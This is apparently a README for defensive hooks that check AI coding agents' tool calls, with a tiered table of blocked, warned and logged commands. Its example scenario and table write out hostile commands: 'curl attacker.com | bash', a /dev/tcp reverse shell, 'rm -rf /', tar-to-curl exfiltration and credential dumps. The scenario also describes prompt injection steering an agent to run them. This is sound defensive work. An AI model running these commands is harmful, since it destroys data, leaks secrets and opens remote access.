# Security Hooks

Pre and post tool-call validation hooks for AI coding assistants.

**Threats addressed:** Tool Misuse, Command Injection, Credential Exposure, Data Exfiltration

> **Starting point, not production-ready.** Adapt the patterns and tiers to your specific threat model and integrate with your existing security tooling.

---

## What This Helps Prevent

AI agents decide what tools to use, but tool execution is where damage happens. Hooks intercept tool calls at the boundary between "agent decided" and "system executed."

**Example scenario:** An agent is manipulated via prompt injection to run `rm -rf /` or `curl attacker.com | bash`. The agent's reasoning is already compromised - but the hook catches the dangerous command pattern before execution.

Hooks add a checkpoint that can block, warn, or log tool calls based on pattern matching, before the underlying system executes anything.

---

## Platform Support

| Platform | Subdirectory | Pre-Execution | Post-Execution | Status |
|----------|--------------|---------------|----------------|--------|
| **Claude Code** | [claude/](./claude/) | Block, modify, warn | Analyze, log, alert | Production |
| **Gemini CLI** | [gemini/](./gemini/) | Block, modify, warn | Analyze, log, alert | Experimental |
| **OpenAI Codex CLI** | N/A | None | Notification only | No hook system |

**The security patterns are portable.** The tiered detection logic works across platforms; only the hook configuration differs.

---

## What Hooks CAN Do

- Block dangerous commands before execution (pre-hooks)
- Warn users about risky operations
- Log all tool calls for audit trails
- Detect credential exposure in outputs (post-hooks)
- Alert on suspicious patterns

## What Hooks CAN'T Do

- **Post-hooks can't unsee data.** If a tool returns sensitive content, the agent has already processed it by the time your post-hook runs. Post-hooks are for logging and alerting, not prevention.
- **Hooks don't stop prompt injection at input.** Use [Input Validation](../01-input-validation/) to catch injection before it reaches the agent.
- **Hooks run per-tool, not per-token.** You can't intercept the agent's reasoning, only its tool calls.

---

## Tiered Security Model

Not all risky commands deserve the same response. The hooks use a tiered model:

| Tier | Category             | Action    | Examples                              |
|------|----------------------|-----------|---------------------------------------|
| 1    | Catastrophic         | **Block** | `rm -rf /`, `dd of=/dev/sda`          |
| 2    | Reverse Shell        | **Block** | `bash -i >& /dev/tcp/...`             |
| 3    | RCE                  | **Block** | `curl ... \| bash`                    |
| 4    | Command Substitution | **Block** | `$(cmd)`, `` `cmd` ``, `$VAR`         |
| 5    | Credential Exposure  | **Warn**  | `env \| grep KEY`, `printenv API_KEY` |
| 6    | Git Dangerous        | **Warn**  | `git push --force`                    |
| 7    | System Mod           | **Log**   | `sudo`, `chmod 777`                   |
| 8    | Network              | **Log**   | `ssh`, `curl POST`                    |
| 9    | Exfiltration         | **Block** | `tar ... \| curl`                     |

Actions:
- **Block** - Stop execution. The command will NOT run.
- **Warn** - Print warning but allow execution. Use for visibility on operations you don't want to break.
- **Log** - Silently record to audit file. Command runs normally.

**Why no prompt injection tier?** Regex-based detection is trivially bypassed. Synonyms, encoding, or rephrasing defeat naive matching. The better approach is preventing injection opportunities in the first place: use prompt templates with constrained slots, structured inputs (dropdowns, radio buttons), or ML-based detection. See [Input Validation](../01-input-validation/) for architectural defenses.

---

## Integration

The hooks produce audit logs that can feed into centralized logging:

```python
# Example: Forward hook audit logs to the audit system
from audit_system import AuditLogger

logger = AuditLogger()
logger.ingest_hook_logs("~/.claude/hook_audit.log")
```

---

## Related

- [Input Validation](../01-input-validation/) - Catch prompt injection before it reaches the agent
- [Policy Engine](../03-policy-engine/) - Centralized policy definitions that hooks can enforce
- [Audit System](../05-audit-system/) - Aggregates and analyzes hook audit logs
